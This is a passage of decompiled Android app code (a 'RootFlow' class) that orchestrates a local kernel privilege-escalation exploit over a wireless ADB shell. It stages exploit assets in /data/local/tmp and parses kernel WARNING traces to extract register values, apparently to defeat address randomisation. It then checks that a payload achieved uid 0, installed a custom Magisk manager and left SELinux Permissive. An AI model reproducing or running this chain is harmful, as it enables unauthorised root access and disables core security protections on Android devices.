            throw new IOException("The installed manager APK is not the full Singularity APK (sha256=" + str2 + ", expected bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03).");
        }
        String str23 = str22;
        String str24 = str2;
        String str25 = str21;
        String str26 = str19;
        String obj7 = StringsKt.trim((CharSequence) exec$default(this, "timeout 20 su -c '/data/local/tmp/asuid " + str22 + " /system/bin/su -c \"id -u\"' 2>/dev/null", 30000, false, 4, null).getStdout()).toString();
        if (!Intrinsics.areEqual(obj7, "0")) {
            throw new IOException("App-UID su failed for manager uid " + str23 + ": '" + obj7 + "'");
        }
        String between2 = companion6.between(stdout2, "===RESULT_BEGIN===", "===RESULT_END===");
        Iterator it4 = CollectionsKt.listOf((Object[]) new String[]{"ROOTBEER_RESULT=1", "payload_rc=0", "enforce=0", "root_backend=magisk", "manager=com.singularity.magisk", "enforce_final=0"}).iterator();
        while (it4.hasNext()) {
            String str27 = (String) it4.next();
            Iterator it5 = it4;
            if (!new Regex("(?m)^" + Pattern.quote(str27) + "$").containsMatchIn(between2)) {
                throw new IOException("rootbeer_result is missing '" + str27 + "':\n" + between2);
            }
            it4 = it5;
        }
        Companion companion7 = INSTANCE;
        String between3 = companion7.between(stdout2, "===PAYLOAD_RESULT_BEGIN===", "===PAYLOAD_RESULT_END===");
        String str28 = between3;
        if (!new Regex("(?m)^sl_magisk_pm=(ok|up_to_date)").containsMatchIn(str28)) {
            throw new IOException("The payload did not install or validate the full manager:\n" + between3);
        }
        if (!new Regex("(?m)^sl_magisk=(ok|already_active)").containsMatchIn(str28)) {
            throw new IOException("The Magisk payload did not report success:\n" + between3);
        }
        String between4 = companion7.between(stdout2, "===SESSION_LOG_BEGIN===", "===SESSION_LOG_END===");
        for (String str29 : CollectionsKt.listOf((Object[]) new String[]{"SESSION_DONE", "app_uid_su=0", "app_uid_su_rc=0", "root_backend=magisk", "FINAL_ENFORCE=Permissive raw=0"})) {
            String str30 = between4;
            String str31 = between4;
            if (!StringsKt.contains$default((CharSequence) str30, (CharSequence) str29, false, 2, (Object) null)) {
                throw new IOException("session.log is missing '" + str29 + "'. Tail:\n" + CollectionsKt.joinToString$default(CollectionsKt.takeLast(StringsKt.lines(str30), 25), "\n", null, null, 0, null, null, 62, null));
            }
            between4 = str31;
        }
        if (StringsKt.contains$default((CharSequence) between4, (CharSequence) "WARNING: Magisk manager package com.singularity.magisk not found", false, 2, (Object) null)) {
            throw new IOException("session.log still reports the Magisk manager package missing.");
        }
        this.log.invoke("  " + markerSection);
        this.log.invoke("  boot=" + marked11 + " (unchanged)");
        this.log.invoke("  magiskd=" + markerSection2 + " version=" + markerSection3);
        this.log.invoke("  selinux=" + marked12 + " raw=" + marked13);
        this.log.invoke("  manager=" + str26);
        this.log.invoke("  manager versionCode=" + i2 + " versionName=" + str25 + " uid=" + str23 + " sha256=" + str24);
        this.log.invoke("  app-UID su (" + str23 + "): " + obj7);
        this.log.invoke("  rootbeer_result: payload_rc=0 root_backend=magisk manager=com.singularity.magisk enforce_final=0");
        this.log.invoke("  session.log: SESSION_DONE app_uid_su=0 app_uid_su_rc=0 FINAL_ENFORCE=Permissive raw=0");
        this.log.invoke("SUCCESS: real uid=0, Magisk su, app-UID su and the full Singularity Magisk manager are active; SELinux remains Permissive. No partition was written.");
        return new FlowResult.Success(CollectionsKt.joinToString$default(arrayList6, "\n", null, null, 0, null, null, 62, null));
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final CharSequence runInner$lambda$4(String str, String name) {
        Intrinsics.checkNotNullParameter(name, "name");
        return "cp \"" + str + "/" + name + "\" \"/data/local/tmp/" + INSTANCE.deviceName(name) + "\" || echo CP_FAIL_" + name;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final CharSequence runInner$lambda$6(String it) {
        Intrinsics.checkNotNullParameter(it, "it");
        return INSTANCE.deviceName(it);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final CharSequence runInner$lambda$7(String it) {
        Intrinsics.checkNotNullParameter(it, "it");
        return INSTANCE.deviceName(it);
    }

    static /* synthetic */ WadbShellResult exec$default(RootFlow rootFlow, String str, int i, boolean z, int i2, Object obj) {
        if ((i2 & 4) != 0) {
            z = true;
        }
        return rootFlow.exec(str, i, z);
    }

    private final WadbShellResult exec(String command, int timeoutMs, boolean retryable) {
        byte[] bytes = command.getBytes(Charsets.UTF_8);
        Intrinsics.checkNotNullExpressionValue(bytes, "getBytes(...)");
        int length = bytes.length;
        if (length > 4000) {
            throw new IOException("Internal command is too long for the ADB bridge (" + length + " bytes).");
        }
        return this.shell.invoke(command, Integer.valueOf(timeoutMs), Boolean.valueOf(retryable));
    }

    private final String precheckCmd() {
        return INSTANCE.lines("echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)", "echo DEVICE=$(getprop ro.product.device)", "echo KERNEL=$(uname -r)", "echo BUILD=$(getprop ro.build.version.incremental)", "echo SHELL_ID=$(id)", "echo ENFORCE=$(getenforce)", "echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)", "echo SU_ID=$(timeout 10 su -c id 2>/dev/null)", "echo PREV_BOOT=$(head -n 1 /data/local/tmp/buffter_exploit.log 2>/dev/null)", "echo APP_BOOT_MARKER=$(cat /data/local/tmp/buffter_app_boot_marker 2>/dev/null)", "echo PROCS_BEGIN", "ps -A -o pid,args", "echo PROCS_END");
    }

    private final String combined(WadbShellResult r) {
        String obj = StringsKt.trim((CharSequence) r.getStderr()).toString();
        return StringsKt.trim((CharSequence) (StringsKt.trim((CharSequence) r.getStdout()).toString() + (obj.length() > 0 ? "\n" + obj : ""))).toString();
    }

    /* compiled from: RootFlow.kt */
    @Metadata(d1 = {"\u0000&\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0000\n\u0002\u0010\t\n\u0000\n\u0002\u0010\b\n\u0000\n\u0002\u0010\u000e\n\u0002\b\r\n\u0002\u0010\u000b\n\u0002\b\u0004\b\u0082\b\u0018\u00002\u00020\u0001B\u001f\u0012\u0006\u0010\u0002\u001a\u00020\u0003\u0012\u0006\u0010\u0004\u001a\u00020\u0005\u0012\u0006\u0010\u0006\u001a\u00020\u0007¢\u0006\u0004\b\b\u0010\tJ\t\u0010\u0010\u001a\u00020\u0003HÆ\u0003J\t\u0010\u0011\u001a\u00020\u0005HÆ\u0003J\t\u0010\u0012\u001a\u00020\u0007HÆ\u0003J'\u0010\u0013\u001a\u00020\u00002\b\b\u0002\u0010\u0002\u001a\u00020\u00032\b\b\u0002\u0010\u0004\u001a\u00020\u00052\b\b\u0002\u0010\u0006\u001a\u00020\u0007HÆ\u0001J\u0013\u0010\u0014\u001a\u00020\u00152\b\u0010\u0016\u001a\u0004\u0018\u00010\u0001HÖ\u0003J\t\u0010\u0017\u001a\u00020\u0005HÖ\u0001J\t\u0010\u0018\u001a\u00020\u0007HÖ\u0001R\u0011\u0010\u0002\u001a\u00020\u0003¢\u0006\b\n\u0000\u001a\u0004\b\n\u0010\u000bR\u0011\u0010\u0004\u001a\u00020\u0005¢\u0006\b\n\u0000\u001a\u0004\b\f\u0010\rR\u0011\u0010\u0006\u001a\u00020\u0007¢\u0006\b\n\u0000\u001a\u0004\b\u000e\u0010\u000f¨\u0006\u0019"}, d2 = {"Lcom/kuki/kukimisu/RootFlow$FilterWarn;", "", "x28", "", "blocks", "", "stamp", "", "<init>", "(JILjava/lang/String;)V", "getX28", "()J", "getBlocks", "()I", "getStamp", "()Ljava/lang/String;", "component1", "component2", "component3", "copy", "equals", "", "other", "hashCode", "toString", "app_release"}, k = 1, mv = {2, 2, 0}, xi = 48)
    private static final /* data */ class FilterWarn {
        private final int blocks;
        private final String stamp;
        private final long x28;

        public static /* synthetic */ FilterWarn copy$default(FilterWarn filterWarn, long j, int i, String str, int i2, Object obj) {
            if ((i2 & 1) != 0) {
                j = filterWarn.x28;
            }
            if ((i2 & 2) != 0) {
                i = filterWarn.blocks;
            }
            if ((i2 & 4) != 0) {
                str = filterWarn.stamp;
            }
            return filterWarn.copy(j, i, str);
        }

        /* renamed from: component1, reason: from getter */
        public final long getX28() {
            return this.x28;
        }

        /* renamed from: component2, reason: from getter */
        public final int getBlocks() {
            return this.blocks;
        }

        /* renamed from: component3, reason: from getter */
        public final String getStamp() {
            return this.stamp;
        }

        public final FilterWarn copy(long x28, int blocks, String stamp) {
            Intrinsics.checkNotNullParameter(stamp, "stamp");
            return new FilterWarn(x28, blocks, stamp);
        }

        public boolean equals(Object other) {
            if (this == other) {
                return true;
            }
            if (!(other instanceof FilterWarn)) {
                return false;
            }
            FilterWarn filterWarn = (FilterWarn) other;
            return this.x28 == filterWarn.x28 && this.blocks == filterWarn.blocks && Intrinsics.areEqual(this.stamp, filterWarn.stamp);
        }

        public int hashCode() {
            return (((Long.hashCode(this.x28) * 31) + Integer.hashCode(this.blocks)) * 31) + this.stamp.hashCode();
        }

        public String toString() {
            return "FilterWarn(x28=" + this.x28 + ", blocks=" + this.blocks + ", stamp=" + this.stamp + ")";
        }

        public FilterWarn(long j, int i, String stamp) {
            Intrinsics.checkNotNullParameter(stamp, "stamp");
            this.x28 = j;
            this.blocks = i;
            this.stamp = stamp;
        }

        public final int getBlocks() {
            return this.blocks;
        }

        public final String getStamp() {
            return this.stamp;
        }

        public final long getX28() {
            return this.x28;
        }
    }

    /* JADX WARN: Multi-variable type inference failed */
    /* JADX WARN: Type inference failed for: r14v1 */
    /* JADX WARN: Type inference failed for: r14v2 */
    /* JADX WARN: Type inference failed for: r14v3, types: [T] */
    /* JADX WARN: Type inference failed for: r14v4 */
    /* JADX WARN: Type inference failed for: r14v8 */
    /* JADX WARN: Type inference failed for: r14v9 */
    /* JADX WARN: Type inference failed for: r15v0 */
    /* JADX WARN: Type inference failed for: r15v1, types: [boolean, int] */
    /* JADX WARN: Type inference failed for: r15v2 */
    /* JADX WARN: Type inference failed for: r15v4 */
    /* JADX WARN: Type inference failed for: r15v5 */
    private final FilterWarn parseFilterWarn(String logText) {
        List<String> groupValues;
        Ref.LongRef longRef = new Ref.LongRef();
        Ref.ObjectRef objectRef = new Ref.ObjectRef();
        objectRef.element = "";
        Ref.IntRef intRef = new Ref.IntRef();
        Ref.BooleanRef booleanRef = new Ref.BooleanRef();
        Ref.BooleanRef booleanRef2 = new Ref.BooleanRef();
        Ref.BooleanRef booleanRef3 = new Ref.BooleanRef();
        Ref.LongRef longRef2 = new Ref.LongRef();
        Ref.ObjectRef objectRef2 = new Ref.ObjectRef();
        objectRef2.element = "";
        int i = 1;
        for (String str : StringsKt.split$default((CharSequence) logText, new String[]{"\n"}, false, 0, 6, (Object) null)) {
            char[] cArr = new char[i];
            cArr[0] = '\r';
            String trimEnd = StringsKt.trimEnd(str, cArr);
            ?? r14 = 0;
            r14 = 0;
            if (StringsKt.contains$default((CharSequence) trimEnd, (CharSequence) "WARNING: CPU:", false, 2, (Object) null)) {
                parseFilterWarn$finishBlock(booleanRef, booleanRef2, booleanRef3, longRef2, longRef, objectRef, objectRef2, intRef);
                booleanRef.element = i;
                booleanRef2.element = StringsKt.contains$default((CharSequence) trimEnd, (CharSequence) "process_preds+0x6c8", false, 2, (Object) null);
                booleanRef3.element = false;
                longRef2.element = 0L;
                MatchResult find$default = Regex.find$default(new Regex("^(\\d\\d-\\d\\d \\d\\d:\\d\\d:\\d\\d)"), trimEnd, 0, 2, null);
                if (find$default != null && (groupValues = find$default.getGroupValues()) != null) {
                    r14 = groupValues.get(i);
                }
                if (r14 == 0) {
                    r14 = "";
                }
                objectRef2.element = r14;
            } else if (booleanRef.element) {
                if (StringsKt.contains$default((CharSequence) trimEnd, (CharSequence) "---[ end trace", false, 2, (Object) null)) {
                    parseFilterWarn$finishBlock(booleanRef, booleanRef2, booleanRef3, longRef2, longRef, objectRef, objectRef2, intRef);
                } else {
                    if (StringsKt.contains$default((CharSequence) trimEnd, (CharSequence) "Comm: wq7x_kprobe", false, 2, (Object) null)) {
                        booleanRef3.element = i;
                    }
                    MatchResult find$default2 = Regex.find$default(new Regex("x28:\\s*([0-9a-fA-F]{8,16})"), trimEnd, 0, 2, null);
                    if (find$default2 != null) {
                        longRef2.element = Long.parseUnsignedLong(find$default2.getGroupValues().get(1), 16);
                        i = 1;
                    } else {
                        i = 1;
                    }
                }
            }
        }
        parseFilterWarn$finishBlock(booleanRef, booleanRef2, booleanRef3, longRef2, longRef, objectRef, objectRef2, intRef);
        return new FilterWarn(longRef.element, intRef.element, (String) objectRef.element);
    }

    /* JADX WARN: Type inference failed for: r3v7, types: [T] */
    private static final void parseFilterWarn$finishBlock(Ref.BooleanRef booleanRef, Ref.BooleanRef booleanRef2, Ref.BooleanRef booleanRef3, Ref.LongRef longRef, Ref.LongRef longRef2, Ref.ObjectRef<String> objectRef, Ref.ObjectRef<String> objectRef2, Ref.IntRef intRef) {
        if (booleanRef.element && booleanRef2.element && booleanRef3.element && longRef.element != 0) {
            longRef2.element = longRef.element;
            objectRef.element = objectRef2.element;
            intRef.element++;
        }
        booleanRef.element = false;
    }

    /* compiled from: RootFlow.kt */
    @Metadata(d1 = {"\u00004\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0002\b\u0003\n\u0002\u0010\u000e\n\u0002\b\u0005\n\u0002\u0010$\n\u0002\b\u0004\n\u0002\u0010\t\n\u0002\b\u0006\n\u0002\u0010 \n\u0002\b\u0007\n\u0002\u0010\u0011\n\u0002\b\t\b\u0086\u0003\u0018\u00002\u00020\u0001B\t\b\u0002¢\u0006\u0004\b\u0002\u0010\u0003J\u0010\u0010\u0014\u001a\u00020\u00052\u0006\u0010\u0015\u001a\u00020\u0005H\u0002J\u0010\u0010\u001b\u001a\u00020\u00052\u0006\u0010\u001c\u001a\u00020\u0010H\u0002J!\u0010\u001d\u001a\u00020\u00052\u0012\u0010\u001e\u001a\n\u0012\u0006\b\u0001\u0012\u00020\u00050\u001f\"\u00020\u0005H\u0002¢\u0006\u0002\u0010 J\u0018\u0010!\u001a\u00020\u00052\u0006\u0010\"\u001a\u00020\u00052\u0006\u0010#\u001a\u00020\u0005H\u0002J \u0010$\u001a\u00020\u00052\u0006\u0010\"\u001a\u00020\u00052\u0006\u0010%\u001a\u00020\u00052\u0006\u0010&\u001a\u00020\u0005H\u0002J\u0018\u0010'\u001a\u00020\u00052\u0006\u0010\"\u001a\u00020\u00052\u0006\u0010#\u001a\u00020\u0005H\u0002R\u000e\u0010\u0004\u001a\u00020\u0005X\u0086T¢\u0006\u0002\n\u0000R\u000e\u0010\u0006\u001a\u00020\u0005X\u0086T¢\u0006\u0002\n\u0000R\u000e\u0010\u0007\u001a\u00020\u0005X\u0086T¢\u0006\u0002\n\u0000R\u000e\u0010\b\u001a\u00020\u0005X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\t\u001a\u00020\u0005X\u0086T¢\u0006\u0002\n\u0000R\u001d\u0010\n\u001a\u000e\u0012\u0004\u0012\u00020\u0005\u0012\u0004\u0012\u00020\u00050\u000b¢\u0006\b\n\u0000\u001a\u0004\b\f\u0010\rR\u000e\u0010\u000e\u001a\u00020\u0005X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\u000f\u001a\u00020\u0010X\u0082\u0004¢\u0006\u0002\n\u0000R\u000e\u0010\u0011\u001a\u00020\u0010X\u0082\u0004¢\u0006\u0002\n\u0000R\u000e\u0010\u0012\u001a\u00020\u0010X\u0082T¢\u0006\u0002\n\u0000R\u000e\u0010\u0013\u001a\u00020\u0005X\u0082T¢\u0006\u0002\n\u0000R\u0017\u0010\u0016\u001a\b\u0012\u0004\u0012\u00020\u00050\u0017¢\u0006\b\n\u0000\u001a\u0004\b\u0018\u0010\u0019R\u0014\u0010\u001a\u001a\b\u0012\u0004\u0012\u00020\u00050\u0017X\u0082\u0004¢\u0006\u0002\n\u0000¨\u0006("}, d2 = {"Lcom/kuki/kukimisu/RootFlow$Companion;", "", "<init>", "()V", "DEVICE_NAME", "", "DEVICE_BUILD", "DEVICE_KERNEL", "BOOT_MARKER_PATH", "APK_SHA256", "EXPECTED_HASHES", "", "getEXPECTED_HASHES", "()Ljava/util/Map;", "EXPLOIT_ARGS", "STATIC_CTYPE", "", "MAX_SLIDE", "SLIDE_MASK", "PAYLOAD_DEVICE_NAME", "deviceName", "asset", "ASSET_NAMES", "", "getASSET_NAMES", "()Ljava/util/List;", "proofPrefixes", "hex", "value", "lines", "parts", "", "([Ljava/lang/String;)Ljava/lang/String;", "marked", "text", "name", "between", "begin", "end", "markerSection", "app_release"}, k = 1, mv = {2, 2, 0}, xi = 48)
    public static final class Companion {
        public /* synthetic */ Companion(DefaultConstructorMarker defaultConstructorMarker) {
            this();
        }

        private Companion() {
        }

        public final Map<String, String> getEXPECTED_HASHES() {
            return RootFlow.EXPECTED_HASHES;
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String deviceName(String asset) {
            return Intrinsics.areEqual(asset, "buffter_payload.sh") ? RootFlow.PAYLOAD_DEVICE_NAME : asset;
        }

        public final List<String> getASSET_NAMES() {
            return RootFlow.ASSET_NAMES;
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String hex(long value) {
            return "0x" + Long.toHexString(value);
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String lines(String... parts) {
            return ArraysKt.joinToString$default(parts, "\n", (CharSequence) null, (CharSequence) null, 0, (CharSequence) null, (Function1) null, 62, (Object) null);
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String marked(String text, String name) {
            MatchResult find$default = Regex.find$default(new Regex("(?m)^" + Pattern.quote(name) + "=(.*)$"), text, 0, 2, null);
            return find$default == null ? "" : StringsKt.trim((CharSequence) find$default.getGroupValues().get(1)).toString();
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String between(String text, String begin, String end) {
            MatchResult find$default = Regex.find$default(new Regex("(?s)" + Pattern.quote(begin) + "\\n(.*?)\\n?" + Pattern.quote(end)), text, 0, 2, null);
            return find$default == null ? "" : StringsKt.trim((CharSequence) find$default.getGroupValues().get(1)).toString();
        }

        /* JADX INFO: Access modifiers changed from: private */
        public final String markerSection(String text, String name) {
            MatchResult find$default = Regex.find$default(new Regex("(?ms)^===" + Pattern.quote(name) + "===\\r?\\n(.*?)(?=^===|\\z)"), text, 0, 2, null);
            return find$default == null ? "" : StringsKt.trim((CharSequence) find$default.getGroupValues().get(1)).toString();
        }
    }
}
